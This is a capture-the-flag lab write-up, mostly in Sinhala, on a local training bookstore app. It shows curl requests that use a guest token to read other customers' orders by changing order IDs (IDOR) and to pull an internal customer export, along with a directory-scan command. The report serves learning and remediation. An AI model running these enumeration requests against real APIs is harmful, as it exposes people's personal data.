# Challenge 2 — The Helpful Bookstore

## Web Reconnaissance & API Access-Control Assessment

| Report field | Value |
|---|---|
| **Challenge** | The Helpful Bookstore |
| **Difficulty / Category** | Easy / Web Recon, API, Broken Access Control |
| **Assessment type** | Black-box testing of a local training application |
| **In-scope target** | `http://127.0.0.1:8000` |
| **Assessment dates** | 20–21 November 2026 (dates visible in the screenshots) |
| **Testing environment** | Kali Linux VM; Firefox; terminal; `curl`; HyperDirb v3 |
| **Report language** | Sinhala with standard English technical terms |
| **Severity status** | Not assigned in the original notes or screenshots |

---

## 1. Executive Summary

මෙම black-box assessment එකේදී local BookNest training application එකේ landing page, client-side JavaScript, login flow, order API සහ internal export endpoint පරීක්ෂා කරන ලදී. Guest account token එක භාවිතයෙන් order list එකේ සඳහන් නොවූ වෙනත් order IDs වෙත ප්‍රවේශ වී customer information ලබාගත හැකි බව නිරීක්ෂණය විය. එම token එකෙන් internal export endpoint එකෙන් customer name සහ phone fields අඩංගු response එකක්ද ලැබුණි. නමුත් එම endpoint එකට authentication අවශ්‍ය නොවන බව තහවුරු කර නැත, මන්ද පරීක්ෂා කළ request එකේ `X-Auth-Token` header එක ඇතුළත් කර තිබුණි.

මෙම report එකේ conclusions සහ evidence screenshots/notes මගින් තහවුරු වන කරුණු වලට පමණක් සීමා කර ඇත. Severity ratings මුල් notes හෝ screenshots වල සටහන් වී නොතිබූ බැවින් ඒවා assign කර නැත.

---

## 2. Scope and Date

### 2.1 Authorized scope

පරීක්ෂා කළේ local training lab එකේ පහත target එක පමණි:

```text
http://127.0.0.1:8000
```

Evidence තුළ පෙනෙන application paths:

- `/`
- `/static/app.js`
- `/api/v1/login`
- `/api/v1/orders`
- `/api/v1/orders/1001`
- `/api/v1/orders/1002`
- `/api/v1/orders/1003`
- `/api/v1/orders/1005`
- `/api/v1/internal/export`

වෙනත් public website, external IP address හෝ third-party service එකක් මෙම assessment එකේ target කර නොමැත.

### 2.2 Assessment dates

Screenshots වල desktop date indicators අනුව activity dates **20 November 2026** සහ **21 November 2026** වේ. Raw notes වල exact start/end times හෝ timezone එකක් සටහන් කර නොමැත.

### 2.3 Environment and tools

- Kali Linux VM (VMware Workstation interface screenshots වල පෙනේ)
- Firefox browser
- `curl`
- HyperDirb v3
- Python 3 local lab launch command: `python3 ctf2_server.py`

---

## 3. Methodology — Step-by-Step

සෑම පියවරක්ම සිදු කළේ ඇයිද, ක්‍රියා කළ ආකාරය සහ evidence එකෙන් නිරීක්ෂණය වූ ප්‍රතිඵල පහතින් දක්වා ඇත.

### Step 1 — Local lab එක ආරම්භ කිරීම

**ඇයි:** Application එකට browser සහ API requests යැවීමට පෙර local lab service එක ක්‍රියාත්මක විය යුතුය.

**Command:**

```bash
python3 ctf2_server.py
```

**Observed target:**

```text
Lab running at http://127.0.0.1:8000
```

මෙම command එක raw notes වල සටහන් කර ඇත. Screenshot 2386 හි terminal background එකේ lab-running message එකද පෙනේ.

### Step 2 — Homepage එක පරීක්ෂා කිරීම

**ඇයි:** Application එකේ නම, beta status, සහ browser එකෙන් පෙනෙන public information හඳුනාගැනීමට.

**Action:** Firefox තුළ පහත URL එක විවෘත කරන ලදී.

```text
http://127.0.0.1:8000/
```

**Observed result:** Page එකේ `BookNest` නම, online bookstore විස්තරය සහ beta status එක පෙන්වයි. එම page එකේ beta testers සඳහා demo account credentials ද පෙන්වයි. Credentials report copy එකේ redact කර ඇත.

**Evidence:** Figure 1 — `Screenshot (2378).png`.

### Step 3 — Homepage HTML source එක පරීක්ෂා කිරීම

**ඇයි:** HTML document එකෙන් load වන client-side resources හඳුනාගෙන, තවදුරටත් පරීක්ෂා කළ යුතු JavaScript file එක සොයාගැනීමට.

**Action:** Browser address bar එකේ page source view එක විවෘත කරන ලදී.

```text
view-source:http://127.0.0.1:8000/
```

**Observed result:** HTML source එකේ පහත script reference එක පෙනේ.

```html
<script src="/static/app.js"></script>
```

HTML source screenshot එකේ demo account credentials ද නැවත පෙනේ; report copy එකේ ඒවා redact කර ඇත.

**Evidence:** Figure 2 — `Screenshot (2381).png`.

### Step 4 — HyperDirb මගින් directory discovery උත්සාහ කිරීම

**ඇයි:** Common wordlist එකක් භාවිතයෙන් application එකේ publicly reachable paths සොයා බැලීමට.

**Command:**

```bash
python3 hyperdirb_v3.py http://127.0.0.1:8000 /usr/share/wordlists/dirb/common.txt
```

**Observed result:** Screenshot එකෙන් command එක run කළ terminal session එක සහ HyperDirb banner එක පෙනේ. Scan results/path list එක screenshot එකේ නොපෙනේ.

**Evidence:** Figure 4 — `Screenshot (2383).png`.

**Evidence limitation:** HyperDirb මගින් හඳුනාගත් directories මෙම report එකේ සඳහන් කර නැත, මන්ද result output එක දෘශ්‍ය සාක්ෂියෙන් තහවුරු කළ නොහැකි බැවිනි.

### Step 5 — Client-side JavaScript file එක පරීක්ෂා කිරීම

**ඇයි:** HTML page එකෙන් හඳුනාගත් `/static/app.js` file එක තුළ API paths, request structure සහ developer comments තිබේදැයි සොයා බැලීමට.

**Browser action:**

```text
view-source:http://127.0.0.1:8000/static/app.js
```

**Terminal command:**

```bash
curl http://127.0.0.1:8000/static/app.js
```

**Observed result:** JavaScript output එකේ පහත කරුණු පෙනේ:

- API base path: `/api/v1`
- Login path: `/login`
- Order detail path pattern: `/orders/` + order ID
- Order-list path: `/orders`
- Authentication header name: `X-Auth-Token`
- Developer comment එකක Flag 1 සඳහන් වේ.

**Flag 1:** `FLAG{javascript_files_leak_the_map}`

**Evidence:** Figures 3, 5 and 6 — screenshots 2382, 2384 and 2385.

### Step 6 — Guest account එකෙන් login වීම

**ඇයි:** API endpoints පරීක්ෂා කිරීම සඳහා login response එකෙන් authentication token එකක් ලබාගැනීමට.

**Request:**

```bash
curl -X POST \
  -H "Content-Type: application/json" \
  -d '{"username":"[REDACTED_DEMO_USER]","password":"[REDACTED_DEMO_PASSWORD]"}' \
  http://127.0.0.1:8000/api/v1/login
```

**Flags and fields:**

- `-X POST` — request එකේ HTTP method එක `POST` ලෙස තෝරයි.
- `-H` — HTTP header එකක් එක් කරයි.
- `Content-Type: application/json` — request body එක JSON ලෙස යවන බව දක්වයි.
- `-d` — request body/data එක යවයි.

**Observed response excerpt:**

```json
{
  "token": "[REDACTED_SESSION_TOKEN]",
  "user": "guest"
}
```

Response එකෙන් `guest` user label එක සහ token field එක ලැබී ඇත. Session token එක screenshot සහ report copy එකේ redact කර ඇත.

**Evidence:** Figure 7 — `Screenshot (2386).png`.

### Step 7 — Login වූ account එකට අදාළ order IDs ලබාගැනීම

**ඇයි:** Order detail endpoint එක පරීක්ෂා කිරීමට පෙර, authenticated account එකට API එකෙන් ලැබෙන order ID list එක baseline එකක් ලෙස සටහන් කරගැනීමට.

**Request:**

```bash
curl -H "X-Auth-Token: [REDACTED_SESSION_TOKEN]" \
  http://127.0.0.1:8000/api/v1/orders
```

**Observed response:**

```json
{
  "your_order_ids": [1001]
}
```

මෙම response එකේ account එකට අදාළ order ID ලෙස `1001` පමණක් පෙන්වයි.

**Evidence:** Figure 8 — `Screenshot (2387).png`.

### Step 8 — Order ID request එක නිවැරදි කිරීම සහ own order එක පරීක්ෂා කිරීම

**ඇයි:** Order list endpoint එක සහ individual order endpoint එක වෙන වෙනම පරීක්ෂා කිරීමට.

මුල් command attempt එකේ `/1001` path එක URL එකට එකතු නොවී වෙනම shell input එකක් ලෙස ගොස් ඇත. Screenshot 2388 හි `zsh: no such file or directory: /1001` result එක පෙනේ. පසුව order ID එක URL එකේම ඇතුළත් කර request එක යවා ඇත.

**Corrected request:**

```bash
curl -H "X-Auth-Token: [REDACTED_SESSION_TOKEN]" \
  http://127.0.0.1:8000/api/v1/orders/1001
```

**Observed response excerpt:**

```json
{
  "customer": "Guest User",
  "item": "Learn Python the Easy Way",
  "order_id": 1001,
  "note": "[FLAG 2 appears in this note]"
}
```

මෙය `guest` account එකේ own order එක සඳහා baseline response එක ලෙස භාවිතා කරන ලදී.

**Flag 2:** `FLAG{logged_in_is_not_the_same_as_allowed}`

**Evidence:** Figure 9 — incorrect path attempt and shell error; Figure 10 — corrected order 1001 request and response.

### Step 9 — වෙනත් order IDs පරීක්ෂා කිරීම (IDOR test)

**ඇයි:** `/api/v1/orders` response එකේ `1001` පමණක් තිබුණත්, වෙනත් order IDs ලබාදීමෙන් වෙනත් customers ලාගේ records වෙත ප්‍රවේශ විය හැකිදැයි පරීක්ෂා කිරීමට.

එකම guest session token එක භාවිතයෙන් පහත requests යවා ඇත.

**Order 1002:**

```bash
curl -H "X-Auth-Token: [REDACTED_SESSION_TOKEN]" \
  http://127.0.0.1:8000/api/v1/orders/1002
```

Response එකේ වෙනත් customer කෙනෙකුගේ name, item, total, address, phone සහ note fields පෙන්වයි. Personal data report evidence copy එකේ redact කර ඇත.

**Flag 3:** `FLAG{idor_someone_elses_order}`

**Evidence:** Figure 12 — `Screenshot (2391).png`.

**Order 1003:**

```bash
curl -H "X-Auth-Token: [REDACTED_SESSION_TOKEN]" \
  http://127.0.0.1:8000/api/v1/orders/1003
```

Response එකේ වෙනත් customer record එකක් සහ contact fields පෙන්වයි. Personal data redact කර ඇත.

**Evidence:** Figure 11 — `Screenshot (2390).png`.

**Order 1005:**

```bash
curl -H "X-Auth-Token: [REDACTED_SESSION_TOKEN]" \
  http://127.0.0.1:8000/api/v1/orders/1005
```

Response එකේ `BookNest Staff` order record එකක් සහ internal export endpoint එක සඳහන් කරන note එකක් පෙන්වයි. Staff contact data redact කර ඇත.

**Evidence:** Figure 13 — `Screenshot (2392).png`.

### Step 10 — Internal export endpoint එක පරීක්ෂා කිරීම

**ඇයි:** Order 1005 response එකේ සඳහන් internal export path එකට guest session token එකෙන් response එකක් ලැබේදැයි පරීක්ෂා කිරීමට.

**Request:**

```bash
curl -H "X-Auth-Token: [REDACTED_SESSION_TOKEN]" \
  http://127.0.0.1:8000/api/v1/internal/export
```

**Observed response excerpt:**

```json
{
  "flag": "FLAG{forgotten_endpoint_no_auth}",
  "customers": [
    {
      "name": "[REDACTED]",
      "phone": "[REDACTED]"
    }
  ]
}
```

Response එකේ customer entries සහ `name` / `phone` fields තිබේ. සම්පූර්ණ list එකේ පුද්ගලික දත්ත report copy එකේ redact කර ඇත.

**Flag 4:** `FLAG{forgotten_endpoint_no_auth}`

**Important evidence qualification:** Request එකේ `X-Auth-Token` header එක ඇතුළත් කර ඇත. එබැවින් මෙම response එක guest token එකෙන් ලබාගත හැකි බව තහවුරු වුවත්, token එකක් නොමැති request එකකටද response ලැබෙන බව මෙම evidence එකෙන් තහවුරු නොවේ.

**Evidence:** Figures 14 and 15 — screenshots 2393 and 2394.

---

## 4. Commands and Flags Reference

### `python3`

```bash
python3 ctf2_server.py
```

Python 3 මගින් local lab start කිරීම සඳහා raw notes වල භාවිතා කළ command එකයි.

### HyperDirb command

```bash
python3 hyperdirb_v3.py http://127.0.0.1:8000 /usr/share/wordlists/dirb/common.txt
```

- `hyperdirb_v3.py` — run කළ scanner script එක.
- `http://127.0.0.1:8000` — පරීක්ෂා කළ local target.
- `/usr/share/wordlists/dirb/common.txt` — භාවිතා කළ wordlist path එක.
- Screenshot එකේ scan result list එක නොපෙනෙන බැවින් discovered paths සඳහන් කර නැත.

### `curl` options used

| Option / field | Meaning | මෙම lab එකේ භාවිතය |
|---|---|---|
| `-X POST` | HTTP method එක නියම කිරීම | Login request එක `POST` ලෙස යැවීම |
| `-H` | HTTP header එකක් එක් කිරීම | `Content-Type` සහ `X-Auth-Token` යැවීම |
| `-d` | Request body/data යැවීම | Login JSON body එක යැවීම |
| URL path | Request එක යොමු කරන API route එක | `/login`, `/orders`, `/orders/{id}`, `/internal/export` |
| `X-Auth-Token` | Application request header එක | Login response එකෙන් ලැබුණු token එක යැවීම |

**Redaction note:** Code blocks වල `[REDACTED_SESSION_TOKEN]`, `[REDACTED_DEMO_USER]` සහ `[REDACTED_DEMO_PASSWORD]` placeholders පමණක් ඇත. ඒවා original values නොවේ. Reproduction එකක් සිදු කරන විට lab session එකෙන් අලුත් token/credentials භාවිතා කළ යුතුය.

---

## 5. Findings Table

| ID | Finding | Severity | Severity reason | Evidence (request → response) | Impact | Recommended fix |
|---|---|---|---|---|---|---|
| O-01 | Homepage එකේ beta demo credentials පෙන්වීම | Not assigned | Raw notes/screenshots වල severity එකක් නැත; page එකේම beta demo account ලෙස label කර ඇත | `GET /` → beta tester demo account details displayed (values redacted) | Page එකට ප්‍රවේශ විය හැකි අයට demo account එකේ login details දැකිය හැක. එම account එකේ intended permission scope එක තහවුරු කර නැත. | Public deployment එකකට demo credentials අවශ්‍ය නොවේ නම් ඉවත්/disable කරන්න. Demo account එකක් අවශ්‍ය නම් isolated test data සහ least privilege භාවිතා කරන්න. |
| F-01 | Client-side JavaScript තුළ developer note සහ API route map අනාවරණය වීම | Not assigned | Raw notes/screenshots වල severity එකක් නැත; route names පෙනීම පමණින් exploitable access bypass එකක් තහවුරු නොවේ | `curl http://127.0.0.1:8000/static/app.js` → `/api/v1`, `/login`, `/orders`, `X-Auth-Token` සහ Flag 1 comment | Application API structure සහ developer note එක client වෙත පෙනේ. වෙනත් unauthorized data access එකක් මෙම finding එකෙන් පමණක් තහවුරු නොවේ. | Production client bundle වල developer comments/test flags ඉවත් කරන්න. API paths රහසිගතව තබාගැනීම මත security රඳවා නොතබා, සෑම API operation එකකම authorization පරීක්ෂා කරන්න. |
| F-02 | Order detail endpoint එකේ IDOR — වෙනත් order records ලබාගැනීම | Not assigned | Raw notes/screenshots වල severity එකක් නැත | `GET /api/v1/orders` → `[1001]`; guest token එකෙන් `/orders/1002`, `/orders/1003`, `/orders/1005` → අදාළ order JSON records ලැබේ | Guest account එකට order list එකේ නොපෙන්වන වෙනත් records වල customer/order/contact fields වෙත ප්‍රවේශය ලැබේ. | සෑම `/orders/{id}` request එකකදීම authenticated user සහ requested order owner එක server-side සසඳන්න. Owner නොවේ නම් data නොදෙන්න; negative authorization tests එකතු කරන්න. |
| F-03 | Internal export endpoint එකෙන් guest token එකට customer export data ලැබීම | Not assigned | Raw notes/screenshots වල severity එකක් නැත; request එකේ token තිබූ නිසා unauthenticated access තහවුරු වී නැත | `GET /api/v1/internal/export` + guest `X-Auth-Token` → `customers` list with `name` / `phone` fields | Guest account token එකෙන් customer contact list එක කියවිය හැකි බව නිරීක්ෂණය විය. Token නැති request එකකට access ලැබේද යන්න තහවුරු කර නැත. | Endpoint එක staff-only නම් explicit role-based authorization යොදන්න. Guest accounts සඳහා deny කරන්න; export එකට අවශ්‍ය අවම fields පමණක් ලබාදෙන්න. |

---

## 6. Flags Captured

| Flag | Where it was found | Evidence |
|---|---|---|
| `FLAG{javascript_files_leak_the_map}` | `/static/app.js` හි developer comment එක | Figures 5–6; screenshots 2384–2385 |
| `FLAG{logged_in_is_not_the_same_as_allowed}` | Guest account එකේ order `1001` response note | Figure 10; screenshot 2389 |
| `FLAG{idor_someone_elses_order}` | Order `1002` response note | Figure 12; screenshot 2391 |
| `FLAG{forgotten_endpoint_no_auth}` | `/api/v1/internal/export` response | Figures 14–15; screenshots 2393–2394 |

---

## 7. Limitations

- HyperDirb command එක run කළ බව screenshot එකෙන් පෙනුණත්, final scan output/path list එක නොපෙනේ. එබැවින් HyperDirb මගින් හඳුනාගත් directories තහවුරු කළ නොහැක.
- `/api/v1/internal/export` වෙත යැවූ request එකේ `X-Auth-Token` header එක තිබුණි. Token නොමැති request එකක් පරීක්ෂා කර නොමැත.
- Curl screenshots වල response body පමණක් පෙනේ. HTTP status codes සහ response headers සටහන් කර නැත.
- Order IDs `1001`, `1002`, `1003`, සහ `1005` පමණක් evidence වල පෙනේ. සියලුම possible IDs පරීක්ෂා කර නැත.
- Demo account එකේ intended permissions සහ production deployment එකක එම credentials භාවිතා වේද යන්න පරීක්ෂා කර නැත.
- API data modification, order update/delete actions හෝ වෙනත් HTTP methods පරීක්ෂා කර නැත.
- Findings සඳහා Critical / High / Medium / Low / Info severity ratings raw notes/screenshots වල නොමැත. එබැවින් severity assign කර නැත.

---

## 8. Lessons Learned

1. Homepage එක සහ HTML source එක පරීක්ෂා කිරීමෙන් client-side resources හඳුනාගැනීමට හැකි විය.
2. JavaScript file එක inspect කිරීමෙන් API base path, endpoint patterns සහ token header name එක සොයාගත හැකි විය.
3. Login වීම පමණක් ප්‍රමාණවත් authorization control එකක් නොවේ. `/orders` endpoint එකෙන් account එකට අදාළ ID එක ලැබුණත්, වෙනත් IDs වෙනස් කර requests යැවූ විට වෙනත් records පෙන්වුණි.
4. Object ID එකක් වෙනස් කර request යැවීමෙන් IDOR issue එකක් තිබේදැයි පරීක්ෂා කළ හැකි විය.
5. Internal endpoint එකක් වෙනත් response එකක සටහනකින් හඳුනාගත හැකි විය. එහෙත් endpoint එක unauthenticated බව ප්‍රකාශ කිරීමට token නොමැති request එකක්ද පරීක්ෂා කළ යුතුය.
6. Command එකක URL path එක සම්පූර්ණයෙන් එකම URL එකට ඇතුළත් කළ යුතුය. `/1001` වෙනම shell input එකක් ලෙස ඇතුළත් කළ විට `zsh` error එකක් ලැබුණි.
7. Evidence screenshots share කිරීමට පෙර authentication tokens, demo credentials සහ customer contact data redact කළ යුතුය.

---

## 9. Evidence Index

මෙම report package එකේ evidence images 15ක් ඇත. Original screenshot filename එක caption එකේ දක්වා ඇත. Credentials, session token values සහ customer contact details අඩංගු screenshots වල shareable copies redact කර ඇත.

### Figure 1 — Homepage

![Figure 1 — Screenshot (2378).png](images/01_homepage.png)

### Figure 2 — Homepage HTML source

![Figure 2 — Screenshot (2381).png](images/02_homepage_html_source.png)

### Figure 3 — Client JavaScript in browser

![Figure 3 — Screenshot (2382).png](images/03_client_js_in_browser.png)

### Figure 4 — HyperDirb invocation

![Figure 4 — Screenshot (2383).png](images/04_hyperdirb_invocation.png)

### Figure 5 — Curl output showing Flag 1

![Figure 5 — Screenshot (2384).png](images/05_curl_client_js_flag.png)

### Figure 6 — Client JavaScript API route map

![Figure 6 — Screenshot (2385).png](images/06_client_js_api_routes.png)

### Figure 7 — Login response

![Figure 7 — Screenshot (2386).png](images/07_login_response.png)

### Figure 8 — Guest account order list

![Figure 8 — Screenshot (2387).png](images/08_list_own_orders.png)

### Figure 9 — Incorrect order path attempt

![Figure 9 — Screenshot (2388).png](images/09_order_id_command_correction.png)

### Figure 10 — Order 1001

![Figure 10 — Screenshot (2389).png](images/10_own_order_1001.png)

### Figure 11 — Order 1003

![Figure 11 — Screenshot (2390).png](images/11_order_1003.png)

### Figure 12 — Order 1002

![Figure 12 — Screenshot (2391).png](images/12_order_1002_idor.png)

### Figure 13 — Staff order 1005

![Figure 13 — Screenshot (2392).png](images/13_staff_order_1005.png)

### Figure 14 — Internal export response

![Figure 14 — Screenshot (2393).png](images/14_internal_export_response.png)

### Figure 15 — Internal export response (continued)

![Figure 15 — Screenshot (2394).png](images/15_internal_export_response_continued.png)

---

## 10. Editor Notes — Review Before Submission

මෙම කොටස report owner/editor සඳහා වේ. පහත items submit කිරීමට පෙර review කළ යුතුය.

### 10.1 Unverified / NOT VERIFIED items

1. **HyperDirb results — NOT VERIFIED:** Screenshot 2383 හි command සහ scanner banner පමණක් පෙනේ; final result list එක නැත. එබැවින් discovered directory names කිසිවක් report එකේ claim කර නැත.
2. **Unauthenticated access to `/api/v1/internal/export` — UNVERIFIED:** Screenshots 2393 සහ 2394 හි request දෙකේම `X-Auth-Token` header එක පෙනේ. Token නොමැති request එකක් evidence අතර නැත. `FLAG{forgotten_endpoint_no_auth}` string එක route එක unauthenticated බවට තනිවම සාක්ෂියක් නොවේ.
3. **Severity ratings — NOT VERIFIED:** Raw notes හෝ screenshots වල severity labels නොමැත. මේ නිසා findings වලට severity assign කර නැත.
4. **Demo account permission scope — UNVERIFIED:** Homepage එකේ account එක beta testers සඳහා demo account ලෙස දක්වා ඇත. එම account එකට නියමිත access scope එක notes/screenshots වලින් තහවුරු නොවේ.
5. **HTTP status codes — NOT VERIFIED:** Screenshots වල curl response bodies පමණක් පෙනේ. `-i` හෝ `-v` output / status code evidence නැත.
6. **Complete order ID coverage — NOT VERIFIED:** Evidence එකේ `1001`, `1002`, `1003`, `1005` පමණක් පරීක්ෂා කර ඇත. වෙනත් IDs ගැන කිසිදු claim එකක් කර නැත.
7. **Client JS disclosure impact — PARTLY UNVERIFIED:** API route names සහ developer note එක පෙනේ. Route names පෙනීම පමණින් unauthorized access තහවුරු නොවේ; එම access-control result එක වෙනම IDOR evidence එකෙන් පෙන්වා ඇත.

### 10.2 Notes and screenshot consistency review

- Raw notes වල internal export flag name එක `no_auth` ලෙස තිබුණත්, screenshots 2393–2394 හි actual request එක `X-Auth-Token` header එකක් සමඟ යවා ඇත. Report එකේ claim එක guest-token access ලෙස සීමා කර ඇත; unauthenticated access **Unverified** ලෙස සලකයි.
- HyperDirb run කළ බව raw notes සහ screenshot 2383 support කරයි. නමුත් scan result output නොපෙනෙන නිසා successful directory discovery claim එකක් ඇතුළත් කර නැත.
- Screenshot 2388 හි `/1001` path එක separate shell input එකක් බවත් `zsh` error එකක් ලැබුණු බවත් පෙනේ. Corrected full URL එක screenshot 2389 හි පෙන්වා ඇත.
- Raw notes වල මුලින් “flags dekak hoya gaththa” යන intermediate note එකක් තිබුණද, පසුව order 1002 සහ internal export response වලින් Flag 3 සහ Flag 4 සටහන් කර ඇත. Final flag list එකේ evidence අනුව flags හතරම දක්වා ඇත.

### 10.3 Credentials, tokens and personal data visible in original screenshots

**Shareable report copies වල පහත values mask කර ඇත. Original screenshot files වෙනස් කර නැත.**

| Original screenshot | Sensitive content visible | Action in report copy |
|---|---|---|
| `Screenshot (2378).png` | Demo account username and password | Redacted |
| `Screenshot (2381).png` | Demo account username and password in HTML source | Redacted |
| `Screenshot (2386).png` | Demo login values and issued session token | Redacted |
| `Screenshot (2387).png` | Session token in request header | Redacted |
| `Screenshot (2388).png` | Session token in request header | Redacted |
| `Screenshot (2389).png` | Session token, customer name, address and phone | Redacted |
| `Screenshot (2390).png` | Session token, customer name, address and phone | Redacted |
| `Screenshot (2391).png` | Session token, customer name, address and phone | Redacted |
| `Screenshot (2392).png` | Session token, staff name and phone | Redacted |
| `Screenshot (2393).png` | Session token and customer names / phone numbers | Redacted |
| `Screenshot (2394).png` | Session token and customer names / phone numbers | Redacted |

**Before external distribution:** confirm that the redacted images do not retain credentials, tokens, phone numbers or addresses in visible areas. The original ZIP contains unredacted source screenshots and should not be shared as the report package.

---

**End of Report**
